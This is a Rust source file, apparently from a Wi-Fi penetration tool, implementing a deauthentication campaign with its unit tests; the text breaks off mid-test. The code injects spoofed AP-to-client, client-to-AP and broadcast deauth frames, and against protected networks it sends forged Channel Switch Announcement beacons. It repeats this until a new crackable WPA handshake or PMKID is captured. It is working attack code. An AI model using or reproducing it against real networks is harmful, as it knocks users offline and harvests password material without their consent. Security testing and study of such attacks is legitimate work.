//! Deauth campaign: provoke a WPA/WPA2-PSK re-handshake for the always-on
//! capture (`campaigns/deauth.py`).
//!
//! Round-robins each associated client with a two-way deauth burst, then a
//! broadcast deauth, then a CSA beacon burst each round, until the passive
//! capture records a NEW crackable handshake (or the user stops). PMF-required
//! targets ignore deauths: CSA only. It needs no fake MAC and no association:
//! a channel-only lease for TX, and the array's live AP view for the stop
//! condition. The always-on capture fills `ap.handshakes`; deauth only kicks
//! clients into re-handshaking.
//!
//! Typed differences (plan §41.9): the baseline's `async with lease` / awaited
//! TX becomes the blocking [`RadioInterface`] surface on the campaign's worker
//! thread (lease released on Drop); `wait_until` settle waits are the
//! injectable [`RadioArray::wait_until`].

use std::collections::BTreeSet;
use std::io;
use std::thread;
use std::time::Duration;

use wifit3_protocol::csa::build_csa_beacon;
use wifit3_protocol::deauth::{build_deauth, deauth_nav_bytes};
use wifit3_protocol::mac::{BROADCAST_MAC, str_to_mac};
use wifit3_types::dot11::PmfPosture;
use wifit3_types::models::AccessPoint;
use wifit3_types::models::handshake_crack::{PSK_CAPTURE_AKMS, crackable_captures};
use wifit3_types::newtypes::Channel;
use wifit3_wireless::radio::{LeaseSpec, RadioArray, RadioInterface};

use crate::campaign::{Campaign, CampaignContext, LogSink};
use crate::csa::csa_target_channel;
use crate::treelog;

/// deauth_client rounds per client per burst.
pub const BURST_ROUNDS: usize = 10;
/// Broadcast-deauth frames at the end of each round.
pub const BCAST_COUNT: usize = 20;
/// Wait after a burst for the provoked handshake to land.
pub const SETTLE_SEC: Duration = Duration::from_secs(6);
/// CSA beacons per burst.
pub const CSA_COUNT: usize = 16;
/// ~one beacon interval (100 TU) between CSA beacons.
pub const CSA_GAP_SEC: Duration = Duration::from_millis(104);
/// Gap between injected frames (the baseline's `asyncio.sleep(0.01)`).
const FRAME_GAP: Duration = Duration::from_millis(10);

/// Per-direction TX-ACK tally for a client-directed de-auth.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct DeauthResult {
    pub client_acks: i64,
    pub client_sent: i64,
    pub ap_acks: i64,
    pub ap_sent: i64,
    pub measured: bool,
}

impl DeauthResult {
    pub fn total_acked(&self) -> i64 {
        self.client_acks + self.ap_acks
    }

    pub fn total_sent(&self) -> i64 {
        self.client_sent + self.ap_sent
    }
}

fn mac_error(error: impl std::fmt::Display) -> io::Error {
    io::Error::new(io::ErrorKind::InvalidInput, error.to_string())
}

/// Spray AP→broadcast de-auth frames. The caller has this card tuned to the
/// AP's channel.
pub fn deauth_broadcast(
    iface: &mut dyn RadioInterface,
    ap_bssid: &str,
    count: usize,
) -> io::Result<usize> {
    let ap_bssid = ap_bssid.to_lowercase();
    let ap_mac = str_to_mac(&ap_bssid).map_err(mac_error)?;
    let frame = build_deauth(
        &BROADCAST_MAC,
        &ap_mac,
        &ap_mac,
        7,
        false,
        deauth_nav_bytes("ff:ff:ff:ff:ff:ff"),
    );
    tracing::info!("Injecting broadcast de-auth ({count}x) from {ap_bssid}");
    for _ in 0..count {
        iface.send_no_wait(&frame)?;
        thread::sleep(FRAME_GAP);
    }
    Ok(count)
}

/// De-auth one client both ways, tallying how many frames each endpoint ACKed.
///
/// AP→Client frames are ACKed by the CLIENT (the ACK's RA is the AP MAC we
/// spoofed as sender); Client→AP frames are ACKed by the AP (RA = the client
/// MAC we spoofed).
pub fn deauth_client(
    iface: &mut dyn RadioInterface,
    ap_bssid: &str,
    client_bssid: &str,
    rounds: usize,
) -> io::Result<DeauthResult> {
    let ap_bssid = ap_bssid.to_lowercase();
    let client_bssid = client_bssid.to_lowercase();
    let ap_mac = str_to_mac(&ap_bssid).map_err(mac_error)?;
    let cl_mac = str_to_mac(&client_bssid).map_err(mac_error)?;
    let client_deauth =
        build_deauth(&cl_mac, &ap_mac, &ap_mac, 7, false, deauth_nav_bytes(&client_bssid));
    let ap_deauth = build_deauth(&ap_mac, &cl_mac, &ap_mac, 7, false, deauth_nav_bytes(&ap_bssid));
    tracing::info!("Injecting client de-auth ({rounds}x pairs): {ap_bssid} <-> {client_bssid}");

    let mut res = DeauthResult { measured: true, ..DeauthResult::default() };
    iface.enable_rx_acks()?;
    let outcome = (|| -> io::Result<()> {
        for _ in 0..rounds {
            let landed_c = iface.send_until_ack(&client_deauth, 0)?;
            res.client_sent += 1;
            if landed_c {
                res.client_acks += 1;
            }
            let landed_a = iface.send_until_ack(&ap_deauth, 0)?;
            res.ap_sent += 1;
            if landed_a {
                res.ap_acks += 1;
            }
            thread::sleep(FRAME_GAP);
        }
        Ok(())
    })();
    iface.disable_rx_acks()?;
    outcome?;
    Ok(res)
}

/// One [`deauth_client`] burst on a device leased for the AP's channel; logs
/// the ACK tally (the Focus menu's per-client "Deauth" action).
pub struct DeauthClientOnce {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    client_mac: String,
    log: LogSink,
}

impl DeauthClientOnce {
    fn emit(&mut self, message: String) {
        (self.log)(message);
    }

    pub fn new(
        array: Box<dyn RadioArray + Send>,
        ap: AccessPoint,
        client_mac: String,
        log: LogSink,
    ) -> Self {
        Self { array, ap, client_mac, log }
    }

    pub fn run(&mut self) {
        self.emit(format!(
            "[bold]Deauthing[/bold] client [bold]{}[/bold]",
            treelog::escape(&self.client_mac)
        ));
        let spec = LeaseSpec {
            channel: self.ap.channel,
            bssid: None,
            enable_rx_acks: false,
            active_monitor: false,
        };
        let outcome = self.array.lease(spec).and_then(|mut lease| {
            deauth_client(
                lease.interface(),
                &self.ap.bssid.to_string(),
                &self.client_mac,
                BURST_ROUNDS,
            )
        });
        let res = match outcome {
            Ok(res) => res,
            Err(error) => {
                tracing::error!("Deauth {} crashed: {error}", self.client_mac);
                self.emit(treelog::leaf(&format!(
                    "{} [dim]({})[/dim]",
                    treelog::on_red("Deauth failed"),
                    treelog::escape(&error.to_string())
                )));
                return;
            }
        };
        self.emit(treelog::branch(&format!(
            "sent {} deauths [dim](AP↔Client ×{})[/dim]",
            res.total_sent(),
            res.client_sent
        )));
        if !res.measured {
            // Card lacks TX-ACK detection, nothing to confirm.
            self.emit(treelog::leaf("[dim]ACKs unknown (device has no TX-ACK)[/dim]"));
            return;
        }
        let detail = format!(
            "[dim](client {}/{}) · AP {}/{})[/dim]",
            res.client_acks, res.client_sent, res.ap_acks, res.ap_sent
        );
        if res.total_acked() != 0 {
            self.emit(treelog::leaf(&format!(
                "[bold][cyan]{}[/cyan]/{} ACKs[/bold] {detail}",
                res.total_acked(),
                res.total_sent()
            )));
        } else {
            self.emit(treelog::leaf(&format!(
                "[bold][red]0[/red]/{} ACKs[/bold] [dim](unacknowledged)[/dim]",
                res.total_sent()
            )));
        }
    }
}

/// One [`deauth_broadcast`] burst on a device leased for the AP's channel (the
/// Focus menu's "Deauth all" action).
pub struct DeauthBroadcastOnce {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    log: LogSink,
}

impl DeauthBroadcastOnce {
    fn emit(&mut self, message: String) {
        (self.log)(message);
    }

    pub fn new(array: Box<dyn RadioArray + Send>, ap: AccessPoint, log: LogSink) -> Self {
        Self { array, ap, log }
    }

    pub fn run(&mut self) {
        self.emit("[bold]Deauthing[/bold] all clients [dim](AP→broadcast)[/dim]".to_string());
        let spec = LeaseSpec {
            channel: self.ap.channel,
            bssid: None,
            enable_rx_acks: false,
            active_monitor: false,
        };
        let outcome = self.array.lease(spec).and_then(|mut lease| {
            deauth_broadcast(lease.interface(), &self.ap.bssid.to_string(), BCAST_COUNT)
        });
        match outcome {
            Ok(sent) => {
                // Broadcast frames are never ACKed: a neutral leaf (no green ✓).
                self.emit(treelog::leaf(&format!("sent {sent} deauths")));
            }
            Err(error) => {
                tracing::error!("Broadcast deauth crashed: {error}");
                self.emit(treelog::leaf(&format!(
                    "{} [dim]({})[/dim]",
                    treelog::on_red("Deauth all failed"),
                    treelog::escape(&error.to_string())
                )));
            }
        }
    }
}

/// Deauth / CSA a WPA/WPA2-PSK target's clients until the capture records a
/// new handshake.
pub struct DeauthCampaign {
    array: Box<dyn RadioArray + Send>,
    ap: AccessPoint,
    pub client_acks: i64,
    pub client_sent: i64,
    pub bcast_sent: i64,
    pub csa_sent: i64,
    pub captured: bool,
    captures_before_start: BTreeSet<(String, Vec<u8>)>,
}

impl DeauthCampaign {
    pub fn new(array: Box<dyn RadioArray + Send>, ap: AccessPoint) -> Self {
        Self {
            array,
            ap,
            client_acks: 0,
            client_sent: 0,
            bcast_sent: 0,
            csa_sent: 0,
            captured: false,
            captures_before_start: BTreeSet::new(),
        }
    }

    fn crackable_captures(&self) -> BTreeSet<(String, Vec<u8>)> {
        match self.array.access_point(&self.ap.bssid.to_string()) {
            Some(live) => crackable_captures(&live),
            None => BTreeSet::new(),
        }
    }

    /// A crackable capture landed since we started; one held before the start
    /// doesn't count.
    fn new_capture(&self) -> bool {
        self.crackable_captures().difference(&self.captures_before_start).next().is_some()
    }

    fn target_clients(&self) -> Vec<String> {
        let target = self.ap.bssid.to_string().to_lowercase();
        let own = self.array.forged_macs();
        self.array
            .clients()
            .into_iter()
            .filter(|(_, client)| {
                client.bssid.map(|bssid| bssid.to_string().to_lowercase()).as_deref()
                    == Some(target.as_str())
            })
            .map(|(mac, _)| mac)
            .filter(|mac| !own.contains(mac))
            .collect()
    }

    fn csa_frame(&self) -> Option<Vec<u8>> {
        let beacon = self.ap.last_beacon_frame.as_ref()?;
        let channel = self.ap.channel.get();
        // A malformed beacon degrades to "no CSA" instead of the baseline's
        // crash-into-the-driver; both are contained, neither sends anything.
        build_csa_beacon(beacon, csa_target_channel(channel, None) as i32, channel as i32, 0).ok()
    }

    fn send_csa_burst(
        &mut self,
        cx: &mut CampaignContext,
        iface: &mut dyn RadioInterface,
        frame: &[u8],
    ) -> io::Result<()> {
        for _ in 0..CSA_COUNT {
            if cx.stopped() {
                return Ok(());
            }
            iface.send_no_wait(frame)?;
            self.csa_sent += 1;
            thread::sleep(CSA_GAP_SEC);
        }
        Ok(())
    }

    fn settle(&self, cx: &CampaignContext) {
        let _ = self.array.wait_until(
            &mut || self.new_capture() || cx.stopped(),
            SETTLE_SEC,
            Duration::from_millis(50),
        );
    }
}

impl Campaign for DeauthCampaign {
    fn key(&self) -> &'static str {
        "deauth"
    }

    fn button_id(&self) -> Option<&'static str> {
        Some("btn-deauth")
    }

    fn idle_label(&self) -> &'static str {
        "AutoDeauth"
    }

    fn run_label(&self) -> &'static str {
        "Stop Deauth"
    }

    /// WPA/WPA2-PSK only: a PSK-family AKM must be confirmed. Hides
    /// WEP/open/SAE-only/unconfirmed.
    fn visible(ap: &AccessPoint) -> bool
    where
        Self: Sized,
    {
        ap.akm_suites.iter().any(|akm| PSK_CAPTURE_AKMS.contains(akm))
    }

    fn ineligible_reason(ap: &AccessPoint) -> Option<String>
    where
        Self: Sized,
    {
        let posture = ap.pmf_posture();
        if (posture == PmfPosture::Required || posture == PmfPosture::Invalid)
            && ap.last_beacon_frame.is_none()
        {
            return Some("PMF required or invalid: CSA needs a captured beacon".to_string());
        }
        None
    }

    fn channel(&self) -> Option<Channel> {
        Some(self.ap.channel)
    }

    fn loop_body(&mut self, cx: &mut CampaignContext) -> Result<(), String> {
        self.captures_before_start = self.crackable_captures();
        let posture = self.ap.pmf_posture();
        let deauth_allowed = posture == PmfPosture::Disabled || posture == PmfPosture::Optional;
        let csa = self.csa_frame();
        if !deauth_allowed && csa.is_none() {
            cx.log(treelog::branch(&format!(
                "{} [dim](nothing to send)[/dim]",
                treelog::on_orange("PMF Required + No beacons seen")
            )));
            return Ok(());
        }
        if !deauth_allowed {
            cx.log(treelog::branch(
                "[italic][orange1]PMF Required:[/orange1] Deauthing with [bold]CSA[/bold] only[/italic]",
            ));
        }
        {
            let mut lease = self
                .array
                .lease(LeaseSpec {
                    channel: self.ap.channel,
                    bssid: None,
                    enable_rx_acks: false,
                    active_monitor: false,
                })
                .map_err(|error| error.to_string())?;
            while !cx.stopped() && !self.new_capture() {
                if deauth_allowed {
                    for mac in self.target_clients() {
                        if cx.stopped() || self.new_capture() {
                            break;
                        }
                        cx.log(treelog::branch(&format!(
                            "Deauthing client [bold]{mac}[/bold] [dim](AP→Client)[/dim]"
                        )));
                        let res = deauth_client(
                            lease.interface(),
                            &self.ap.bssid.to_string(),
                            &mac,
                            BURST_ROUNDS,
                        )
                        .map_err(|error| error.to_string())?;
                        self.client_sent += res.total_sent();
                        self.client_acks += res.total_acked();
                        self.settle(cx);
                    }
                    if cx.stopped() || self.new_capture() {
                        break;
                    }
                    cx.log(treelog::branch(
                        "Deauthing [bold]all clients[/bold] [dim](AP→broadcast)[/dim]",
                    ));
                    self.bcast_sent += deauth_broadcast(
                        lease.interface(),
                        &self.ap.bssid.to_string(),
                        BCAST_COUNT,
                    )
                    .map_err(|error| error.to_string())?
                        as i64;
                    self.settle(cx);
                }
                if cx.stopped() || self.new_capture() || csa.is_none() {
                    continue;
                }
                cx.log(treelog::branch(
                    "Spoofing [bold]CSA beacons[/bold] [dim](Channel Switch Announcement)[/dim]",
                ));
                self.send_csa_burst(cx, lease.interface(), csa.as_deref().unwrap())
                    .map_err(|error| error.to_string())?;
                self.settle(cx);
            }
        }
        self.captured = self.new_capture();
        Ok(())
    }
}
#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::AtomicBool;
    use std::sync::{Arc, Mutex};

    use wifit3_protocol::mac::mac_to_str;
    use wifit3_types::models::{Client, Handshake};
    use wifit3_types::newtypes::{Bssid, MacAddress};
    use wifit3_wireless::radio::RadioLease;

    const BSSID: &str = "aa:bb:cc:dd:ee:01";
    const CLIENT_1: &str = "02:00:00:00:00:01";
    const CLIENT_2: &str = "02:00:00:00:00:02";

    // ----- the fake radio (the baseline's wlan_interface() driver mock + _SentFrames) -----

    type Hook = Arc<dyn Fn() + Send + Sync>;
    type AckRule = Arc<dyn Fn(&[u8]) -> bool + Send + Sync>;

    #[derive(Default)]
    struct FakeIfaceState {
        client_calls: Vec<String>,
        bcast_frames: Vec<Vec<u8>>,
        csa_frames: Vec<Vec<u8>>,
        events: Vec<String>,
        burst_frames: Vec<Vec<u8>>,
        enable_calls: usize,
        disable_calls: usize,
        on_client: Option<Hook>,
        on_bcast: Option<Hook>,
        on_csa: Option<Hook>,
        ack_rule: Option<AckRule>,
    }

    /// A recording interface: every frame the campaign injects lands here, and
    /// the test hooks fire exactly where the baseline's driver-mock
    /// side_effects fire (burst boundaries / send_no_wait dispatch).
    #[derive(Clone, Default)]
    struct FakeIface(Arc<Mutex<FakeIfaceState>>);

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            Channel::new(6)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, _callback: wifit3_wireless::radio::RxCallback) -> u64 {
            0
        }
        fn unregister_rx_callback(&mut self, _id: u64) {}
        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            let mut state = self.0.lock().unwrap();
            if frame.first() == Some(&0xC0) {
                state.bcast_frames.push(frame.to_vec());
                state.events.push("bcast".to_string());
                if let Some(hook) = &state.on_bcast {
                    hook();
                }
            } else {
                state.csa_frames.push(frame.to_vec());
                state.events.push("csa".to_string());
                if let Some(hook) = &state.on_csa {
                    hook();
                }
            }
            Ok(())
        }
        fn send_until_ack(&mut self, frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            let mut state = self.0.lock().unwrap();
            state.burst_frames.push(frame.to_vec());
            Ok(match &state.ack_rule {
                Some(rule) => rule(frame),
                None => true,
            })
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            let mut state = self.0.lock().unwrap();
            state.enable_calls += 1;
            state.burst_frames.clear();
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            let mut state = self.0.lock().unwrap();
            state.disable_calls += 1;
            let client = state.burst_frames.first().map(|frame| mac_to_str(&frame[4..10]));
            if let Some(client) = client {
                state.client_calls.push(client);
                state.events.push("client".to_string());
                if let Some(hook) = &state.on_client {
                    hook();
                }
            }
            Ok(())
        }
    }

    struct FakeLease(FakeIface);

    impl RadioLease for FakeLease {
        fn interface(&mut self) -> &mut dyn RadioInterface {
            &mut self.0
        }
        fn active_monitor_mac(&self) -> Option<[u8; 6]> {
            None
        }
        fn set_random_mac(&mut self) -> std::io::Result<[u8; 6]> {
            Err(std::io::Error::other("no active monitor"))
        }
    }

    struct FakeArray {
        ap: Arc<Mutex<AccessPoint>>,
        clients: Arc<Mutex<Vec<(String, Client)>>>,
        forged: Arc<Mutex<Vec<String>>>,
        iface: FakeIface,
    }

    impl FakeArray {
        fn new(ap: AccessPoint, clients: Vec<(String, Client)>) -> Self {
            Self {
                ap: Arc::new(Mutex::new(ap)),
                clients: Arc::new(Mutex::new(clients)),
                forged: Arc::new(Mutex::new(Vec::new())),
                iface: FakeIface::default(),
            }
        }
        fn ap_handle(&self) -> Arc<Mutex<AccessPoint>> {
            self.ap.clone()
        }
        fn iface_handle(&self) -> FakeIface {
            self.iface.clone()
        }
    }

    impl RadioArray for FakeArray {
        fn wait_until(
            &self,
            condition: &mut dyn FnMut() -> bool,
            _timeout: Duration,
            _poll: Duration,
        ) -> bool {
            // The baseline's _WlanArrayNoSettle: settle waits are wall-clock.
            condition()
        }
        fn lease(&self, _spec: LeaseSpec) -> io::Result<Box<dyn RadioLease + Send>> {
            Ok(Box::new(FakeLease(self.iface.clone())))
        }
        fn access_point(&self, bssid: &str) -> Option<AccessPoint> {
            let ap = self.ap.lock().unwrap();
            (ap.bssid.to_string().to_lowercase() == bssid.to_lowercase()).then(|| ap.clone())
        }
        fn clients(&self) -> Vec<(String, Client)> {
            self.clients.lock().unwrap().clone()
        }
        fn forged_macs(&self) -> Vec<String> {
            self.forged.lock().unwrap().clone()
        }
        fn guessid(&self, _ap: &AccessPoint) -> String {
            String::new()
        }
        fn decloak(
            &self,
            _ap: &AccessPoint,
            _ssid: &str,
            _method: &str,
            _reveal_frame: Option<Vec<u8>>,
        ) {
        }
        fn set_handshake_pmkid_akm(&self, _bssid: &str, _client_mac: &str, _akm: u8) {}
    }

    // ----- fixtures (the baseline's _target / _pmkid_hs / _BEACON) -----

    fn hex(text: &str) -> Vec<u8> {
        (0..text.len())
            .step_by(2)
            .map(|index| u8::from_str_radix(&text[index..index + 2], 16).expect("hex"))
            .collect()
    }

    fn beacon() -> Vec<u8> {
        hex(concat!(
            "80000000",
            "ffffffffffff",
            "aabbccddee01aabbccddee01",
            "0000",
            "0000000000000000",
            "64001104",
            "0007",
            "544553544e4554",
            "030106",
        ))
    }

    fn target(pmf_required: bool, pmf_capable: bool, beacon: Option<Vec<u8>>) -> AccessPoint {
        let mut ap = AccessPoint::new(Bssid::parse(BSSID).expect("bssid"));
        ap.channel = Channel::new(6);
        ap.ssid = Some("TESTNET".to_string());
        ap.pmf_required = pmf_required;
        ap.pmf_capable = pmf_capable;
        ap.akm_suites = vec![2];
        ap.last_beacon_frame = beacon;
        ap
    }

    /// A crackable capture: plain-PSK PMKID (AKM 2).
    fn pmkid_hs(client_mac: &str) -> Handshake {
        pmkid_hs_with(client_mac, 0x11)
    }

    fn pmkid_hs_with(client_mac: &str, fill: u8) -> Handshake {
        let mut handshake = Handshake::new(
            Bssid::parse(BSSID).expect("bssid"),
            MacAddress::parse(client_mac).expect("client mac"),
        );
        handshake.pmkid = Some(vec![fill; 16]);
        handshake.pmkid_akm = Some(2);
        handshake
    }

    fn mixed_offer_pmkid_hs(client_mac: &str) -> Handshake {
        let mut handshake = pmkid_hs(client_mac);
        handshake.pmkid_akm = None;
        handshake.akm_offered = vec![1, 2];
        handshake
    }

    fn client(mac: &str) -> (String, Client) {
        let mut station = Client::new(MacAddress::parse(mac).expect("client mac"));
        station.bssid = Some(Bssid::parse(BSSID).expect("bssid"));
        (mac.to_string(), station)
    }

    fn silent_log() -> LogSink {
        Box::new(|_message| {})
    }

    fn context(stop: Arc<AtomicBool>) -> CampaignContext {
        CampaignContext::new(stop, silent_log())
    }

    // ----- the campaign loop (the baseline's test_deauth.py campaign tests) -----

    #[test]
    fn round_robins_clients_then_broadcasts_and_stops_on_capture() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1), client(CLIENT_2)]);
        let iface = array.iface_handle();
        let ap_shared = array.ap_handle();
        iface.0.lock().unwrap().on_bcast = Some(Arc::new(move || {
            ap_shared
                .lock()
                .unwrap()
                .handshakes
                .insert(MacAddress::parse(CLIENT_1).expect("mac"), pmkid_hs(CLIENT_1));
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(Arc::new(AtomicBool::new(false)))).unwrap();

        let state = iface.0.lock().unwrap();
        assert_eq!(state.client_calls, vec![CLIENT_1.to_string(), CLIENT_2.to_string()]);
        assert_eq!(state.bcast_frames.len(), BCAST_COUNT);
        assert!(camp.captured);
        assert_eq!(camp.client_sent, 40);
        assert_eq!(camp.client_acks, 40);
        assert_eq!(camp.bcast_sent, 20);
    }

    #[test]
    fn pre_existing_handshake_does_not_stop_instantly() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        array
            .ap_handle()
            .lock()
            .unwrap()
            .handshakes
            .insert(MacAddress::parse(CLIENT_1).expect("mac"), pmkid_hs(CLIENT_1));
        let iface = array.iface_handle();
        let stop = Arc::new(AtomicBool::new(false));
        let stop_hook = stop.clone();
        iface.0.lock().unwrap().on_client = Some(Arc::new(move || {
            stop_hook.store(true, std::sync::atomic::Ordering::SeqCst);
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(stop)).unwrap();

        let state = iface.0.lock().unwrap();
        assert_eq!(state.client_calls, vec![CLIENT_1.to_string()]); // it DID deauth
        assert!(state.bcast_frames.is_empty()); // stopped before the broadcast
        assert!(!camp.captured); // no NEW capture beyond the baseline
    }

    #[test]
    fn no_clients_broadcasts_each_round() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![]);
        let iface = array.iface_handle();
        let ap_shared = array.ap_handle();
        iface.0.lock().unwrap().on_bcast = Some(Arc::new(move || {
            ap_shared
                .lock()
                .unwrap()
                .handshakes
                .insert(MacAddress::parse(CLIENT_1).expect("mac"), pmkid_hs(CLIENT_1));
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(Arc::new(AtomicBool::new(false)))).unwrap();

        let state = iface.0.lock().unwrap();
        assert!(state.client_calls.is_empty());
        assert_eq!(state.bcast_frames.len(), BCAST_COUNT);
        assert!(camp.captured);
    }

    #[test]
    fn a_replaced_capture_is_new_though_the_count_stays_the_same() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        array
            .ap_handle()
            .lock()
            .unwrap()
            .handshakes
            .insert(MacAddress::parse(CLIENT_1).expect("mac"), pmkid_hs(CLIENT_1));
        let iface = array.iface_handle();
        let ap_shared = array.ap_handle();
        let bursts = Arc::new(Mutex::new(0usize));
        let stop = Arc::new(AtomicBool::new(false));
        let (bursts_hook, stop_hook, ap_hook) = (bursts.clone(), stop.clone(), ap_shared.clone());
        iface.0.lock().unwrap().on_client = Some(Arc::new(move || {
            let mut count = bursts_hook.lock().unwrap();
            *count += 1;
            if *count == 1 {
                ap_hook.lock().unwrap().handshakes.insert(
                    MacAddress::parse(CLIENT_1).expect("mac"),
                    pmkid_hs_with(CLIENT_1, 0x22),
                );
            } else {
                stop_hook.store(true, std::sync::atomic::Ordering::SeqCst);
            }
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(stop)).unwrap();

        assert!(camp.captured);
    }

    #[test]
    fn mixed_offer_pmkid_is_not_a_campaign_capture() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        array
            .ap_handle()
            .lock()
            .unwrap()
            .handshakes
            .insert(MacAddress::parse(CLIENT_1).expect("mac"), mixed_offer_pmkid_hs(CLIENT_1));
        let iface = array.iface_handle();
        let stop = Arc::new(AtomicBool::new(false));
        let stop_hook = stop.clone();
        iface.0.lock().unwrap().on_client = Some(Arc::new(move || {
            stop_hook.store(true, std::sync::atomic::Ordering::SeqCst);
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        assert!(camp.crackable_captures().is_empty());
        camp.loop_body(&mut context(stop)).unwrap();
        assert!(!camp.captured);
    }

    #[test]
    fn visible_requires_psk() {
        let with = |akms: Vec<u8>, pmf_required: bool| {
            let mut ap = target(pmf_required, false, Some(beacon()));
            ap.akm_suites = akms;
            ap
        };
        assert!(DeauthCampaign::visible(&with(vec![2], false)));
        assert!(DeauthCampaign::visible(&with(vec![4], false))); // FT-PSK (WPA*04)
        assert!(!DeauthCampaign::visible(&with(vec![0x13], false))); // no mode
        assert!(!DeauthCampaign::visible(&with(vec![8], false))); // SAE
        assert!(!DeauthCampaign::visible(&with(vec![], false))); // WEP/open
        assert!(DeauthCampaign::visible(&with(vec![2], true))); // PMF: CSA
    }

    #[test]
    fn pmf_required_without_a_beacon_is_ineligible() {
        assert!(DeauthCampaign::ineligible_reason(&target(true, true, None)).is_some());
        assert!(DeauthCampaign::ineligible_reason(&target(true, true, Some(beacon()))).is_none());
        assert!(DeauthCampaign::ineligible_reason(&target(false, false, None)).is_none());
    }

    #[test]
    fn invalid_pmf_without_mfpc_needs_a_beacon_for_csa() {
        assert!(DeauthCampaign::ineligible_reason(&target(true, false, None)).is_some());
    }

    #[test]
    fn csa_burst_follows_the_deauths() {
        let ap = target(false, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        let iface = array.iface_handle();
        let ap_shared = array.ap_handle();
        iface.0.lock().unwrap().on_csa = Some(Arc::new(move || {
            ap_shared
                .lock()
                .unwrap()
                .handshakes
                .insert(MacAddress::parse(CLIENT_1).expect("mac"), pmkid_hs(CLIENT_1));
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(Arc::new(AtomicBool::new(false)))).unwrap();

        let state = iface.0.lock().unwrap();
        let mut expected = vec!["client".to_string()];
        expected.extend(std::iter::repeat_n("bcast".to_string(), BCAST_COUNT));
        expected.extend(std::iter::repeat_n("csa".to_string(), CSA_COUNT));
        assert_eq!(state.events, expected);
        assert!(camp.captured);
        let first = &state.csa_frames[0];
        assert_eq!(&first[..2], &[0x80, 0x00]);
        assert!(first.windows(2).any(|window| window == [0x25, 0x03]));
    }

    #[test]
    fn pmf_required_sends_csa_only() {
        let ap = target(true, true, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        let iface = array.iface_handle();
        let csa_count = Arc::new(Mutex::new(0usize));
        let stop = Arc::new(AtomicBool::new(false));
        let (count_hook, stop_hook) = (csa_count.clone(), stop.clone());
        iface.0.lock().unwrap().on_csa = Some(Arc::new(move || {
            let mut count = count_hook.lock().unwrap();
            *count += 1;
            if *count == 3 {
                stop_hook.store(true, std::sync::atomic::Ordering::SeqCst);
            }
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(stop)).unwrap();

        let state = iface.0.lock().unwrap();
        assert!(state.client_calls.is_empty());
        assert!(state.bcast_frames.is_empty());
        assert_eq!(camp.csa_sent, 3);
        assert!(state.events.iter().all(|event| event == "csa"));
    }

    #[test]
    fn invalid_pmf_sends_csa_only() {
        let ap = target(true, false, Some(beacon()));
        let array = FakeArray::new(ap.clone(), vec![client(CLIENT_1)]);
        let iface = array.iface_handle();
        let csa_count = Arc::new(Mutex::new(0usize));
        let stop = Arc::new(AtomicBool::new(false));
        let (count_hook, stop_hook) = (csa_count.clone(), stop.clone());
        iface.0.lock().unwrap().on_csa = Some(Arc::new(move || {
            let mut count = count_hook.lock().unwrap();
            *count += 1;
            if *count == 3 {
                stop_hook.store(true, std::sync::atomic::Ordering::SeqCst);
            }
        }));

        let mut camp = DeauthCampaign::new(Box::new(array), ap);
        camp.loop_body(&mut context(stop)).unwrap();

        let state = iface.0.lock().unwrap();
        assert!(state.client_calls.is_empty());
        assert!(state.bcast_frames.is_empty());
        assert_eq!(camp.csa_sent, 3);
        assert!(state.events.iter().all(|event| event == "csa"));
    }

    // ----- the TX helpers (the baseline's frame-level tests) -----

    #[test]
    fn deauth_sets_unicast_ack_nav() {
        let mut iface = FakeIface::default();
        deauth_client(&mut iface, "aa:bb:cc:dd:ee:ff", "00:11:22:33:44:55", 1).unwrap();
        let state = iface.0.lock().unwrap();
        // client_deauth addr1 = client (unicast) → NAV 0x013A (little-endian)
        assert_eq!(state.burst_frames[0][4..10], hex("001122334455"));
        assert_eq!(&state.burst_frames[0][2..4], &[0x3a, 0x01]);
        // ap_deauth addr1 = AP (unicast) → NAV 0x013A
        assert_eq!(state.burst_frames[1][4..10], hex("aabbccddeeff"));
        assert_eq!(&state.burst_frames[1][2..4], &[0x3a, 0x01]);
    }

    #[test]
    fn deauth_client_tallies_per_direction_acks() {
        let mut iface = FakeIface::default();
        let ap_mac = hex("aabbccddeeff");
        iface.0.lock().unwrap().ack_rule =
            Some(Arc::new(move |frame: &[u8]| frame.get(10..16) == Some(ap_mac.as_slice())));

        let res = deauth_client(&mut iface, "aa:bb:cc:dd:ee:ff", "00:11:22:33:44:55", 4).unwrap();

        let state = iface.0.lock().unwrap();
        assert_eq!(state.enable_calls, 1);
        assert_eq!(state.disable_calls, 1);
        assert!(res.measured);
        assert_eq!(res.client_sent, 4);
        assert_eq!(res.ap_sent, 4);
        assert_eq!(res.client_acks, 4); // client heard us, AP silent
